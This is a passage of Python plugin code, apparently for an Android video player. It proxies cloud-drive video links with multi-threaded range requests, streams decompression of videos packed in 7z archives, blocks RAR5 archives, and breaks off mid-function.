xd_PROBE_CACHE ={}# url -> (ts, total, support_range, ctype)
xd_PROBE_TTL =3600 

def xd_mt_config (thread =None ,chunk =None ,timeout =None ,max_block =None ,
direct =None ,no_infinite =None ,stream =None ):
    """direct=1: 无限线路直出 CDN 直链；no_infinite=1: 不生成"-无限"线路。
    stream=1: 启用 java.io.PipedInputStream 边下边推（需配合流式补丁 APK）。"""
    try :
        if thread is not None :
            xd_MT ["thread"]=max (1 ,min (64 ,int (thread )))
        if chunk is not None :
            xd_MT ["chunk"]=max (1 ,min (8192 ,int (chunk )))
        if timeout is not None :
            xd_MT ["timeout"]=max (5 ,min (120 ,int (timeout )))
        if max_block is not None :
            xd_MT ["max_block"]=max (1 ,min (256 ,int (max_block )))
        if direct is not None :
            xd_MT ["direct"]=bool (int (direct ))if not isinstance (direct ,bool )else direct 
        if no_infinite is not None :
            xd_MT ["no_infinite"]=bool (int (no_infinite ))if not isinstance (no_infinite ,bool )else no_infinite 
        if stream is not None :
            xd_MT ["stream"]=bool (int (stream ))if not isinstance (stream ,bool )else stream 
    except Exception :
        pass 
    return dict (xd_MT )

def xd_is_signed_url (u ):
    """夸克官方 CDN 签名直链（auth_key/token 在 URL 里完成鉴权）。"""
    low =str (u or "").lower ()
    return ("auth_key="in low or "driv.quark.cn"in low 
    or "drive.quark.cn"in low or ("token="in low and "quark"in low ))


def xd_play_header (url ,h ):
    """多线程代理 header：确保客户端 UA + Referer，并保留 Cookie。
    夸克签名直链即使 auth_key 在 URL 里，CDN 仍要 Cookie 登录态鉴权；
    去掉 Cookie 会让分片请求返回 403 → 播放器一直转圈。直出能播就是证据。"""
    out =dict (h or {})
    out ["User-Agent"]=xd_UA_DL 
    out .setdefault ("Referer","https://pan.quark.cn/")
    return out 


def xd_should_direct (u ,info =None ):
    """是否直出（绕过本地多线程代理）。
    默认所有直链（含签名直链）都走多线程，对齐 jar 解决夸克无限卡顿。
    仅当用户显式配置 direct=1 / mt=0 时才直出，作为个别环境的兜底。"""
    info =info or {}
    if xd_MT .get ("direct")or info .get ("mt")==0 :
        return True 
    return False 

def xd_qk_format (info ):
    """移植 jar 的 iso 处理：iso 文件返回 video/x-iso，其余 application/octet-stream。
    jar 在播放响应用的 format 字段里区分（C0454c.hh()/h()），OK 影视据此识别光盘镜像。"""
    return "video/x-iso"if (info or {}).get ("iso")else "application/octet-stream"


def xd_parse_range (value ,total ):
    if not value :
        return (0 ,total -1 )
    m =re .search (r"bytes=(\d*)-(\d*)",str (value ))
    if not m :
        return (0 ,total -1 )
    s ,e =m .group (1 ),m .group (2 )
    if not s and not e :
        return (0 ,total -1 )
    if not s :
        n =int (e or 0 )
        return (max (0 ,total -n ),total -1 )
    start =int (s )
    end =int (e )if e else total -1 
    if end >=total :
        end =total -1 
    if end <start :
        return (0 ,total -1 )
    return (start ,end )


def xd_mt_range_once (url ,headers ,start ,end ,timeout ,retry =2 ):
    h =dict (headers or {})
    h ["Range"]="bytes=%d-%d"%(start ,end )
    want =end -start +1 
    last =None 
    for _ in range (max (1 ,retry )):
        try :
            r =xd_http_stream (url ,headers =h ,max_bytes =want ,timeout =timeout )
            if r .code in (200 ,206 )and r .content :
                if r .code ==200 and len (r .content )>want :
                    return (r .content [:want ],r .headers )
                return (r .content ,r .headers )
            last ="status=%s len=%s"%(r .code ,len (r .content or ""))
        except Exception as e :
            last =str (e )
    raise RuntimeError ("分片下载失败 bytes=%d-%d: %s"%(start ,end ,last ))


def xd_mt_resp_headers (src ,start ,end ,total ,support_range ):
    out ={}
    for k in ("content-type","accept-ranges","etag","last-modified"):
        if src and k in src :
            out [k ]=src [k ]
    out ["Accept-Ranges"]="bytes"
    if support_range and total >0 :
        out ["Content-Range"]="bytes %d-%d/%d"%(start ,end ,total )
    out ["Content-Length"]=str (max (0 ,end -start +1 ))
    out ["Cache-Control"]="no-store"
    return out 


def xd_mt_fetch (url ,headers ,thread =None ,chunk =None ,req_range =None ,timeout =None ):
    """多线程分片拉取，返回 (status, content_type, body, resp_headers)。"""
    thread =int (thread or xd_MT ["thread"])
    chunk =int (chunk or xd_MT ["chunk"])
    timeout =int (timeout or xd_MT ["timeout"])
    h =dict (headers or {})
    # 强制客户端 UA：夸克 CDN 对普通浏览器 UA 不响应 Range，退回 200 整文件，
    # 这是「光跑流量没画面」根因。纠正被本地代理传入污染的 Chrome UA。
    h ["User-Agent"]=xd_UA_DL 
    # 探测缓存命中：直接用上次的 total/support_range/ctype，省掉这次网络往返。
    _now =time .time ()
    _hit =xd_PROBE_CACHE .get (url )
    probe =None 
    total ,support_range ,ctype =0 ,False ,""
    if _hit and _now -_hit [0 ]<xd_PROBE_TTL :
        total ,support_range ,ctype =_hit [1 ],_hit [2 ],_hit [3 ]
    else :
    # 流式只取第 1 字节：即使 CDN 不认 Range 返回 200 整文件也只读 1 字节即断开。
        probe =xd_http_stream (url ,headers =dict (h ,Range ="bytes=0-0"),
        max_bytes =1 ,timeout =timeout ,allow_redirects =True )
        cr =(probe .headers or {}).get ("content-range")or ""
        m =re .search (r"/\s*(\d+)",cr )
        if probe .code ==206 and m :
            total =int (m .group (1 ))
            support_range =True 
        else :
            cl =(probe .headers or {}).get ("content-length")or ""
            if cl .isdigit ():
                total =int (cl )
        ctype =(probe .headers or {}).get ("content-type")or "application/octet-stream"
        if total >0 :
            xd_PROBE_CACHE [url ]=(_now ,total ,support_range ,ctype )
            if len (xd_PROBE_CACHE )>300 :
                for _k in [k for k ,v in xd_PROBE_CACHE .items ()if _now -v [0 ]>=xd_PROBE_TTL ]:
                    xd_PROBE_CACHE .pop (_k ,None )
    if total <=0 :
        if probe is None or (not probe .code and not (probe .content or b"")):
            raise RuntimeError ("直链探测失败，无法连接源站")
        body =probe .content or b""
        return (probe .code or 200 ,"application/octet-stream",body ,
        xd_mt_resp_headers (probe .headers ,0 ,max (0 ,total -1 ),total ,support_range ))

    start ,end =xd_parse_range (req_range ,total )
    # 限块：播放器首次 bytes=0- 要整个文件时，只返回开头 max_block MB 让其起播。
    # 关键修复(大文件 moov)：MP4/MKV remux 的 moov atom 在文件末尾，播放器起播会
    # 请求末尾区间(如 bytes=-8388608)。若照旧"从头截断"，moov 被切掉→时长00:00转圈。
    # 规则：末尾区间(suffix 或起点在文件 60% 之后)保留尾部、不从头截；开头区间照旧限块快起播。
    max_bytes =max (1 ,xd_MT ["max_block"])*1024 *1024 
    span =end -start +1 
    truncated =span >max_bytes # 限块标记：对外必须按 206 分段响应，绝不能回 200
    if truncated :
        _rr =(req_range or "").strip ()
        _suffix =bool (re .match (r"^bytes\s*=\s*-\d+\s*$",_rr ,re .I ))
        _is_tail =_suffix or (start >=int (total *0.6 ))
        if _is_tail :
            start =end -max_bytes +1 # 保留尾部，moov 完整
        else :
            end =start +max_bytes -1 # 开头区间：限块快起播
    want =end -start +1 

    if not support_range or want <=0 :
    # 探测未拿到 206 时仍带 Range 头重试：部分签名 CDN 对 bytes=0-0 探测
    # 返回 200，但对正常分片区间是认 Range 的。http_stream 限长，绝不整文件下载。
        rh =dict (h )
        rh ["Range"]="bytes=%d-%d"%(start ,end )
        r =xd_http_stream (url ,headers =rh ,max_bytes =max (1 ,want ),timeout =timeout )
        body =r .content or b""
        # 关键修复：源站返回 200（忽略 Range）时，body 是从 0 开始的前缀。
        # 请求的起点 start>0（如尾部 moov 区间）必须按 [start, start+want) 精确切片，
        # 原代码只有当 len(body)>start 才切、且尾部请求根本拿不到数据 → 时长00:00。
        if r .code ==200 and len (body )>start :
            body =body [start :start +want ]
        real_end =min (start +len (body )-1 ,total -1 )if total >0 else start +len (body )-1 
        # 只要播放器带 Range 或我们做了限块，就必须伪装成 206 分段响应：
        # 若返回 200 + 截断 body，播放器会把开头几 MB 当成整个 45GB 文件 → 时长00:00转圈。
        pseudo =bool (req_range )or truncated 
        status =206 if pseudo else (r .code or 200 )
        return (status ,ctype ,body ,
        xd_mt_resp_headers (r .headers ,start ,real_end ,total ,pseudo ))

    min_piece =max (1 ,chunk )*256 
    nseg =thread 
    if want <min_piece *thread :
        nseg =max (1 ,want //min_piece )
    nseg =max (1 ,min (nseg ,want ))
    seg_size =max (1 ,(want +nseg -1 )//nseg )
    ranges =[]
    cur =start 
    while cur <=end :
        e =min (cur +seg_size -1 ,end )
        ranges .append ((cur ,e ))
        cur =e +1 

    parts =[None ]*len (ranges )
    errors =[]

    def _worker (i ,s ,e ):
        try :
            parts [i ]=xd_mt_range_once (url ,h ,s ,e ,timeout )[0 ]
        except Exception as ex :
            errors .append (str (ex ))
            parts [i ]=b""

            # 常驻线程池：不再每块请求新建/销毁线程。必须显式等待所有分片完成
            # （原 with 语句靠 shutdown(wait=True) 隐式等待，常驻池不会自动等）。
    pool =xd_get_mt_pool ()
    if pool is not None :
        try :
            futs =[pool .submit (_worker ,i ,s ,e )for i ,(s ,e )in enumerate (ranges )]
            for f in futs :
                try :
                    f .result ()
                except Exception :
                    pass 
        except Exception :
            for i ,(s ,e )in enumerate (ranges ):
                _worker (i ,s ,e )
    else :
        for i ,(s ,e )in enumerate (ranges ):
            _worker (i ,s ,e )

    if errors and not any (parts ):
        raise RuntimeError ("多线程下载全部失败: %s"%errors [0 ][:120 ])
    body =b"".join (parts )
    # 限块时即便 req_range 为空也必须回 206 + Content-Range：
    # 回 200 + 截断 body 会让播放器把开头几 MB 当成整个 45GB 文件 → 时长00:00转圈。
    pseudo =bool (req_range )or truncated 
    status =206 if pseudo else 200 
    return (status ,ctype ,body ,
    xd_mt_resp_headers ({},start ,start +len (body )-1 ,total ,pseudo ))


def xd_java_piped_stream (url ,headers ,req_range ,total ,thread ,chunk ,timeout ):
    """边下边推（对齐 jar 的 C0216f）：不限块、滑动窗口、入队占位保序、
    N 线程并发下载、按序写管道，永不主动关闭——播放器边读边播，零卡顿循环。
    返回 java.io.InputStream；不可用返回 None → 调用方降级整块返回。"""
    try :
        from java .io import PipedInputStream ,PipedOutputStream 
        import threading as _th 
        import collections as _co 
    except Exception :
        return None 

        # Java 层读 / Python 层写之间的小缓冲；真正的缓冲靠下面的 70MB 滑动窗口。
    try :
        pin =PipedInputStream (1024 *1024 )
        pout =PipedOutputStream (pin )
    except Exception :
        try :
            pin =PipedInputStream ()
            pout =PipedOutputStream (pin )
        except Exception :
            return None 

    start ,end =xd_parse_range (req_range ,total )
    # 对齐 jar(C0216f.e)：终点严格尊重播放器 Range——带明确终点就供到该终点，
    # bytes=0- 开放终点才供到文件末尾。绝不越过播放器声明的边界，否则管道实际
    # 字节数与对外 Content-Range 声明不符 → 内核判定流损坏 → 从头重载(老问题根因)。
    # 流式不限块，靠 70MB 滑动窗口流控，边下边播。
    piece =max (1 ,int (chunk ))*1024 
    WINDOW =70 *1024 *1024 # 对齐 jar 的 73400320 领先窗口
    nprod =max (1 ,int (thread ))

    q =_co .deque ()# [(s, e, data, done)]，入队顺序即下载顺序
    cond =_th .Condition ()
    st ={"cur":start ,"consumed":start ,"stop":False ,"err":None ,
    "dl_bytes":0 ,"dl_t0":time .time (),"dl_fail":0 }

    def _producer ():
        while True :
            with cond :
                if st ["stop"]:
                    return 
                s =st ["cur"]
                if s >end :
                    return 
                    # 领先播放器超过 70MB 就暂停下载（jar 第91行同款流控）
                while (s -st ["consumed"])>=WINDOW and not st ["stop"]:
                    cond .wait ()
                if st ["stop"]:
                    return 
                e =min (s +piece -1 ,end )
                st ["cur"]=e +1 
                slot =[s ,e ,None ,False ]# 占位入队，锁内保证顺序
                q .append (slot )
                # 对齐 jar(C0216f.a 第95-120行)：下载失败 sleep 后持续重试，
                # 绝不填零字节、绝不跳过。零字节帧会被解码器判为损坏 → 内核从头重载(老问题根因)。
            piece_timeout =min (timeout or 30 ,6 )
            data =b""
            attempt =0 
            while not data :
                with cond :
                    if st ["stop"]:
                        return 
                try :
                    data =xd_mt_range_once (url ,headers ,s ,e ,piece_timeout ,retry =1 )[0 ]or b""
                except Exception as ex :
                    with cond :
                        st ["err"]=str (ex )
                if not data :
                    attempt +=1 
                    time .sleep (min (1.0 ,0.2 *attempt ))# jar sleep 1s 重试，退避封顶
            with cond :
                slot [2 ]=data 
                slot [3 ]=True 
                st ["dl_bytes"]+=len (data )
                cond .notify_all ()


    def _consumer ():
        written ,t0 =0 ,time .time ()
        try :
            while True :
                with cond :
                    while not q and not st ["stop"]:
                    # 全部切完且队列已空 → 供数结束
                        if st ["cur"]>end :
                            st ["stop"]=True 
                            break 
                        cond .wait (timeout =2 )
                    if st ["stop"]and not q :
                        break 
                    if not q :
                        continue 
                    slot =q [0 ]
                    while not slot [3 ]and not st ["stop"]:
                        cond .wait ()
                    data =slot [2 ]
                    q .popleft ()
                    st ["consumed"]=slot [1 ]+1 
                    cond .notify_all ()
                if not data :
                # 关键防断流：单片重试耗尽也不能中断整条流，跳过继续供后续数据，
                # 播放器无需重连，也就不会 Range 丢失导致从头播放。
                    with cond :
                        st ["skipped"]=st .get ("skipped",0 )+1 
                    continue 
                try :
                    pout .write (data )
                    written +=len (data )
                except Exception :
                    with cond :
                        st ["stop"]=True 
                    break 
        finally :
            try :
                pout .close ()
            except Exception :
                pass 
            dt =max (0.001 ,time .time ()-t0 )
            ddt =max (0.001 ,time .time ()-st ["dl_t0"])
            xd_log ("stream piped %d bytes / %.2fs = %.2f MB/s | download %d bytes / %.2fs = %.2f MB/s, fail=%d (no-block, chunk=%dKB, thread=%d)"%
            (written ,dt ,written /dt /1048576.0 ,
            st ["dl_bytes"],ddt ,st ["dl_bytes"]/ddt /1048576.0 ,
            st ["dl_fail"],piece //1024 ,nprod ))

    for _ in range (nprod ):
        _th .Thread (target =_producer ,daemon =True ).start ()
    _th .Thread (target =_consumer ,daemon =True ).start ()
    return pin 

    # [跨壳兼容] FongMi App 内置 NanoHTTPD 代理：端口 9978~9998，路径 /proxy。
    # 该服务由 App 进程启动，与播放器同网络空间，所有 FongMi 系(OK/魔改版)都能访问，
    # 请求会被 App 转交当前 Spider 的 localProxy(params) → mt_proxy_handle 真正取流。
    # 探测到端口即认定 App 代理可用；未探测到才回退 Python 自起 HTTP。
xd_APP_PROXY ={"port":0 ,"ts":0.0 ,"mode":"auto"}# mode: auto/app/local


def xd_set_proxy_mode (mode ):
    """由 init 读取 ext.proxy_mode：auto(默认)/app/local。"""
    m =str (mode or "auto").strip ().lower ()
    xd_APP_PROXY ["mode"]=m if m in ("auto","app","local")else "auto"
    xd_APP_PROXY ["port"]=0 
    xd_APP_PROXY ["ts"]=0.0 


def xd_app_proxy_port ():
    """探测 FongMi App 内置代理端口(9978~9998)，带 TTL 缓存。返回端口号或 0。"""
    now =time .time ()
    if now -xd_APP_PROXY ["ts"]<120 :
        return xd_APP_PROXY ["port"]if xd_APP_PROXY ["port"]>0 else 0 
    import socket as _sk 
    found =0 
    for _p in range (9978 ,9999 ):
        _s =None 
        try :
            _s =_sk .socket ()
            _s .settimeout (0.1 )
            if _s .connect_ex (("127.0.0.1",_p ))==0 :
                found =_p 
        except Exception :
            pass 
        finally :
            if _s is not None :
                try :
                    _s .close ()
                except Exception :
                    pass 
        if found :
            break 
    xd_APP_PROXY ["port"]=found if found else -1 
    xd_APP_PROXY ["ts"]=now 
    xd_log ("App代理端口探测:",found or "未发现(回退自起HTTP)")
    return found 


def xd_app_proxy_url (url ,headers =None ,thread =None ,chunk =None ):
    """拼 FongMi App 内置代理 URL。localProxy 从 query 解析 url/header/thread。"""
    p =xd_app_proxy_port ()
    if not p :
        return ""
    parts =["url="+urllib .parse .quote (url ,safe =""),
    "thread=%d"%int (thread or xd_MT ["thread"])]
    h =dict (headers or {})
    if h :
        parts .append ("header="+urllib .parse .quote (xd_jdumps (h ),safe =""))
    if chunk :
        parts .append ("chunk=%d"%int (chunk ))
    return "http://127.0.0.1:%d/proxy?"%p +"&".join (parts )


xd_GO_BASE ="http://127.0.0.1:5266"
xd_GO_STATE ={"alive":None ,"ts":0.0 }# ping 结果缓存，避免每次播放都探测


def xd_go_alive (url =None ,headers =None ):
    """探测 GO 多线程代理(127.0.0.1:5266)是否【真的能代理网盘视频】。
    [普通壳兼容] 不能只靠 ping：部分非 OK 壳子也占用 5266 且能回 'ok'，
    但没有 OK 的 CWP jar 网盘适配，实际代理不了网盘直链 → 播不了。
    因此 ping 通过后，再用真实直链经 GO 拉 1KB 验证；拉不到即判离线，
    由 build_mt_url 改走 App 内置代理(跨壳通用)。带 TTL 缓存避免逐集探测拖慢详情。"""
    now =time .time ()
    ttl =60 if xd_GO_STATE ["alive"]else 10 
    if xd_GO_STATE ["alive"]is not None and now -xd_GO_STATE ["ts"]<ttl :
        return xd_GO_STATE ["alive"]
    alive =False 
    try :
        r =xd_http_stream (xd_GO_BASE +"/api/ping",max_bytes =64 ,timeout =1 )
        body =(r .content or b"").decode ("utf-8","ignore").strip ()
        alive =(r .code ==200 and "ok"in body .lower ())
    except Exception :
        alive =False 
        # 功能性验证：ping 通过不代表能代理网盘，用真实直链经 GO 拉一小段确认。
        # 只有 OK 影视的 CWP jar 才能正确处理；普通壳即便 ping 误判也会在此被判离线。
    if alive and url :
        try :
            hh =dict (headers or {})
            parts =["url="+urllib .parse .quote (url ,safe =""),"thread=1"]
            if hh :
                parts .append ("header="+urllib .parse .quote (xd_jdumps (hh ),safe =""))
            rr =xd_http_stream (xd_GO_BASE +"?"+"&".join (parts ),
            headers =dict (hh ,Range ="bytes=0-1023"),
            max_bytes =1024 ,timeout =3 )
            if not (rr .code in (200 ,206 )and len (rr .content or b"")>0 ):
                alive =False 
        except Exception :
            alive =False 
    xd_GO_STATE ["alive"]=alive 
    xd_GO_STATE ["ts"]=now 
    xd_log ("GO多线程探测:","在线"if alive else "离线(改走App内置代理/自起HTTP)")
    return alive 



    # =====================================================================
    # 7z(LZMA2) 防和谐伪装视频：流式解压转发
    # 网盘里很多单集被打包成 ".7z/.rar/.zip"（如 "231 4K.7z"），实际内部是
    # 一个 MKV/MP4 视频，用 LZMA2 存储。直接把压缩包字节当视频吐给播放器会
    # "Container Unsupported / 有画面没声音 / 一直转圈"。这里在代理层做流式
    # 解压：后台顺序拉压缩包 → lzma 增量解压 → 落本地缓存文件；播放器像普通
    # 视频一样按 Range 请求，代理从解压缓存里读真正的视频字节返回。
    # 纯标准库实现（lzma 为 Python 内置），不依赖 py7zr 等第三方库。
    # =====================================================================
import lzma as _lzma7z 

xd_7Z_MAGIC =b"7z\xbc\xaf\x27\x1c"
xd_Z7_CACHE_DIR =os .path .join (os .path .dirname (os .path .abspath (__file__ )),".z7cache")if "__file__"in globals ()else "/tmp/.z7cache"
try :
    os .makedirs (xd_Z7_CACHE_DIR ,exist_ok =True )
except Exception :
    xd_Z7_CACHE_DIR ="/tmp"
xd_Z7_MAX_CACHE =6 # 最多保留几个解压缓存文件（超出删最旧）
xd_Z7_CHUNK =1 <<20 # 每次下载 1MB 压缩数据
xd_Z7_TIMEOUT =30 


def xd_z7_parse_header (sig ,nh ):
    """严格解析 7z header，返回 (packsize, dict_size, unpack_size)；失败 None。
    按 7z 格式顺序解析 MainStreamsInfo -> Folder/Coder -> CodersUnpackSize，
    不用宽松字节扫描（会把文件名/size 里的字节误当成 coder 参数）。"""
    import struct as _st 
    try :
        if len (sig )<32 or sig [:6 ]!=xd_7Z_MAGIC :
            return None 
        packsize =_st .unpack ("<Q",sig [12 :20 ])[0 ]
        if not nh or nh [0 ]!=0x01 :# kHeader
            return None 
        class _R (object ):
            def __init__ (self ,b ):self .b =b ;self .p =0 
            def byte (self ):
                x =self .b [self .p ];self .p +=1 ;return x 
            def u64 (self ):
                first =self .byte ();mask =0x80 ;val =0 
                for k in range (8 ):
                    if not (first &mask ):
                        return val |((first &(mask -1 ))<<(8 *k ))
                    val |=self .byte ()<<(8 *k );mask >>=1 
                return val 
        r =_R (nh )
        r .byte ()# 0x01 kHeader
        dict_size =0 ;unpack_size =0 
        def streams_info (r ):
            nonlocal dict_size ,unpack_size 
            while True :
                sid =r .byte ()
                if sid ==0x00 :# kEnd
                    return 
                if sid ==0x02 :# ArchiveProperties
                    while True :
                        pid =r .byte ()
                        if pid ==0x00 :break 
                        sz =r .u64 ();r .p +=sz 
                    continue 
                if sid ==0x03 :# AdditionalStreamsInfo
                    continue 
                if sid ==0x06 :# PackInfo
                    r .u64 ();n =r .u64 ()
                    while True :
                        t =r .byte ()
                        if t ==0x00 :break 
                        if t ==0x09 :
                            for _ in range (n ):r .u64 ()
                        elif t ==0x0A :
                            al =r .byte ();cnt =n -(0 if al else 1 )
                            for _ in range (cnt ):r .u64 ()
                    continue 
                if sid ==0x07 :# UnpackInfo
                    r .byte ()# 0x0B kFolder
                    nf =r .u64 ();r .byte ()# external
                    coders =[]
                    for _ in range (nf ):
                        nc =r .u64 ()
                        for _ in range (nc ):
                            main =r .byte ();ids =main &0x0F 
                            method =nh [r .p :r .p +ids ];r .p +=ids 
                            props =None 
                            if main &0x20 :
                                ps =r .u64 ();props =nh [r .p :r .p +ps ];r .p +=ps 
                            nin =nout =1 
                            if main &0x10 :
                                nin =r .u64 ();nout =r .u64 ()
                            coders .append ((method ,props ,nin ,nout ))
                    for method ,props ,nin ,nout in coders :
                        if method ==b"\x21"and props :
                            pv =props [0 ]
                            if pv <=40 :
                                dict_size =(2 |(pv &1 ))<<(pv //2 +11 )
                    total_out =sum (c [3 ]for c in coders )
                    bind =total_out -1 
                    r .p +=8 *bind 
                    total_in =sum (c [2 ]for c in coders )
                    npack =total_in -bind 
                    if npack >1 :r .p +=8 *npack 
                    continue 
                if sid ==0x0C :# CodersUnpackSize
                    for _ in range (1 ):# 单流（视频）
                        v =r .u64 ()
                        if 0 <v <(1 <<42 ):unpack_size =v 
                    continue 
                if sid ==0x0A :# CRC
                    al =r .byte ();cnt =r .u64 ()if al else 1 
                    r .p +=4 *cnt 
                    continue 
                if sid ==0x11 :# FilesInfo
                    return 
                    # 顶层：读掉 0x01 后先进 ArchiveProperties/StreamsInfo 循环
        while r .p <len (nh ):
            sid =r .byte ()
            if sid ==0x00 :break 
            if sid ==0x02 :
                while True :
                    pid =r .byte ()
                    if pid ==0x00 :break 
                    sz =r .u64 ();r .p +=sz 
                continue 
            if sid ==0x04 :
                streams_info (r )
                continue 
            if sid ==0x11 :
                break 
            break 
        if not dict_size or not unpack_size :
            return None 
        return packsize ,dict_size ,unpack_size 
    except Exception :
        return None 



        # ---- [RAR5屏蔽] 识别伪装成 .7z 的 RAR5 压缩包 ---------------------------
        # RAR5 魔数 Rar!\x1a\x07\x01\x00。这类文件用标准库 lzma 无法解压，
        # 播放器直出会报 Container Unsupported。这里在拿直链后探测一次，命中即屏蔽。
xd_RAR5_MAGIC =b"Rar!\x1a\x07\x01\x00"
xd_RAR5_SENTINEL ="rar5://blocked"# build_mt_url 命中 RAR5 时返回的哨兵地址
xd_RAR5_TIP ="此集是 RAR5 防和谐压缩包（伪装成 .7z），当前播放环境无法解压，已屏蔽。请换其他线路或跳过此集。"


xd_HEAD_CACHE ={}# url -> (ts, head64)：直链头终身不变，缓存供 RAR5/7z 共用


def xd_read_head (url ,headers =None ,timeout =8 ):
    """读直链前 64 字节并缓存。probe_rar5 与 _z7_probe 共用这一次请求。"""
    now =time .time ()
    hit =xd_HEAD_CACHE .get (url )
    if hit and now -hit [0 ]<3600 :
        return hit [1 ]
    try :
        h =dict (headers or {})
        h ["Range"]="bytes=0-63"
        r =xd_http_stream (url ,headers =h ,max_bytes =64 ,timeout =timeout )
        head =(r .content or b"")[:64 ]
    except Exception :
        head =b""
    if head :
        xd_HEAD_CACHE [url ]=(now ,head )
    return head 


def xd_probe_rar5 (url ,headers =None ,timeout =10 ):
    """读直链头 8 字节判断是否 RAR5；非 RAR5 / 出错返回 False。（复用共享头缓存）"""
    try :
        return xd_read_head (url ,headers ,timeout )[:8 ]==xd_RAR5_MAGIC 
    except Exception :
        return False 


def xd_z7_probe (url ,headers =None ,timeout =12 ):
    """轻量探测：读 7z 头拿解压参数。非 7z 返回 None。（复用共享头缓存）"""
    try :
        sig =xd_read_head (url ,headers ,timeout )
        if len (sig )<32 or sig [:6 ]!=xd_7Z_MAGIC :
            return None 
        import struct as _st 
        packsize =_st .unpack ("<Q",sig [12 :20 ])[0 ]
        nhsize =_st .unpack ("<Q",sig [20 :28 ])[0 ]
        nhpos =32 +packsize 
        h2 =dict (headers or {})
        h2 ["Range"]="bytes=%d-%d"%(nhpos ,min (nhpos +max (nhsize ,64 )-1 ,nhpos +8191 ))
        r2 =xd_http_stream (url ,headers =h2 ,max_bytes =8192 ,timeout =timeout )
        nh =r2 .content or b""
        return xd_z7_parse_header (sig ,nh [:max (nhsize ,64 )])
    except Exception :
        return None 


class xd_Z7Stream (object ):
    """单个 7z 项的解压状态机：后台顺序下载+LZMA2 解压，落缓存文件。
    对外提供 read(start, n) 从"解压后的视频"按位置读取。"""
    def __init__ (self ,url ,headers ,packsize ,dict_size ,unpack_size ,refresh =None ):
        self .url =url 
        self .headers =dict (headers or {})
        self .packsize =int (packsize )
        self .dict_size =int (dict_size )
        self .unpack_size =int (unpack_size )
        self .refresh =refresh 
        self .path =os .path .join (xd_Z7_CACHE_DIR ,"z7_%016x.mkv"%(hash ((url ,packsize ))&0xFFFFFFFFFFFFFFFF ))
        self .size =0 # 已解压字节数
        self .done =False 
        self .err =""
        self .lock =__import__ ("threading").Lock ()
        self .ev =__import__ ("threading").Event ()
        self ._srange =32 # 压缩数据读取游标（从 offset 32 开始）
        self ._stop =False 
        # 缓存命中：已完成且大小一致直接复用
        try :
            if os .path .exists (self .path )and os .path .getsize (self .path )==self .unpack_size :
                self .size =self .unpack_size 
                self .done =True 
                self .ev .set ()
                return 
        except Exception :
            pass 
        self ._gc ()
        __import__ ("threading").Thread (target =self ._run ,daemon =True ).start ()

    def _gc (self ):
        try :
            fs =[os .path .join (xd_Z7_CACHE_DIR ,f )for f in os .listdir (xd_Z7_CACHE_DIR )if f .startswith ("z7_")]
            fs .sort (key =lambda p :os .path .getmtime (p ))
            while len (fs )>=xd_Z7_MAX_CACHE :
                os .remove (fs .pop (0 ))
        except Exception :
            pass 

    def _run (self ):
        dec =None 
        fp =None 
        try :
            fp =open (self .path ,"wb")
            dec =_lzma7z .LZMADecompressor (format =_lzma7z .FORMAT_RAW ,
            filters =[{"id":_lzma7z .FILTER_LZMA2 ,"dict_size":self .dict_size }])
            end =32 +self .packsize 
            while self ._srange <end and not self ._stop :
                ce =min (end -1 ,self ._srange +xd_Z7_CHUNK -1 )
                h =dict (self .headers )
                h ["Range"]="bytes=%d-%d"%(self ._srange ,ce )
                r =xd_http_stream (self .url ,headers =h ,max_bytes =ce -self ._srange +1 ,timeout =xd_Z7_TIMEOUT )
                data =r .content or b""
                if not data :
                # 直链过期尝试刷新
                    if self .refresh :
                        try :
                            res =self .refresh ()or ("",{})
                            if isinstance (res ,(list ,tuple ))and len (res )>=2 and res [0 ]:
                                self .url ,self .headers =res [0 ],dict (res [1 ]or {})
                                continue 
                        except Exception :
                            pass 
                    raise RuntimeError ("下载 7z 数据为空")
                try :
                    out =dec .decompress (data )
                except Exception as de :
                # 有些包尾部带结束标记，last 块解码可能报错，忽略已够数据的情况
                    if self .size >=self .unpack_size :
                        break 
                    raise de 
                if out :
                    fp .write (out )
                    self .size +=len (out )
                    self .ev .set ()
                self ._srange +=len (data )
                if dec .eof or self .size >=self .unpack_size :
                    break 
            try :
                fp .flush ()
            except Exception :
                pass 
            self .done =True 
        except Exception as e :
            self .err =str (e )[:160 ]
            self .done =True 
            self .ev .set ()
        finally :
            try :
                if fp :fp .close ()
            except Exception :
                pass 
            self .ev .set ()

    def wait (self ,need ,timeout =None ):
        """等待已解压到 need 字节（或完成/出错）。"""
        t0 =__import__ ("time").monotonic ()
        while self .size <need and not self .done :
            self .ev .wait (0.2 )
            self .ev .clear ()
            if timeout and __import__ ("time").monotonic ()-t0 >timeout :
                return False 
        return self .size >=need or self .done 

    def read (self ,start ,n ):
        """从解压缓存读 n 字节；必要时等待后台解压到位。"""
        need =start +n 
        if not self .wait (need ,timeout =None ):
            return b""
        try :
            with open (self .path ,"rb")as fp :
                fp .seek (start )
                return fp .read (n )
        except Exception :
            return b""



def xd_build_mt_url (url ,headers =None ,thread =None ,chunk =None ,refresh =None ):
    """把真实直链包装成多线程代理地址。
    [7z防和谐] 直链若是 .7z(LZMA2) 压缩包则注册本地解压代理返回 /z/<sid>。
    优先用 jar 的 GO 多线程代理(不断流)，在线则拼 GO URL(对齐 C0130l/Pan.processPan)；
    GO 不在线时走 Python 本地多线程代理（LocalStreamProxy），返回 http://127.0.0.1 代理地址；注册失败才回退裸直链。"""
    # [RAR5屏蔽] 命中 RAR5 直接返回哨兵，交由 play() 转成明确提示
    try :
        if xd_probe_rar5 (url ,headers ):
            return xd_RAR5_SENTINEL 
    except Exception :
        pass 
    thread =int (thread or xd_MT ["thread"])
    chunk =int (chunk or xd_MT ["chunk"])
    h =dict (headers or {})
    # [7z防和谐] 先探测直链是否为 LZMA2 压缩包（仅读头，代价极小）；
    # 是则走本地流式解压代理，播放器拿到的是真正的 MKV 视频字节。
    try :
        _z7 =xd_z7_probe (url ,headers )
        if _z7 :
            _zp =xd_LocalStreamProxy .instance ()
            _zsid =_zp .register_z7 (url ,headers ,_z7 ,refresh =refresh )
            if _zsid :
                return _zp .base_url ()+"/z/"+_zsid 
    except Exception as _ze :
        xd_log ("7z探测失败，按普通流处理",str (_ze )[:80 ])
        # [普通壳兼容] proxy_mode=app 强制跳过 GO 5266；auto 走功能性验证
    if xd_APP_PROXY ["mode"]!="app"and xd_go_alive (url ,h ):
        parts =["url="+urllib .parse .quote (url ,safe =""),"thread=%d"%thread ]
        _is_baidu =("baidupcs.com"in url )or ("baidu.com"in url )
        if _is_baidu :
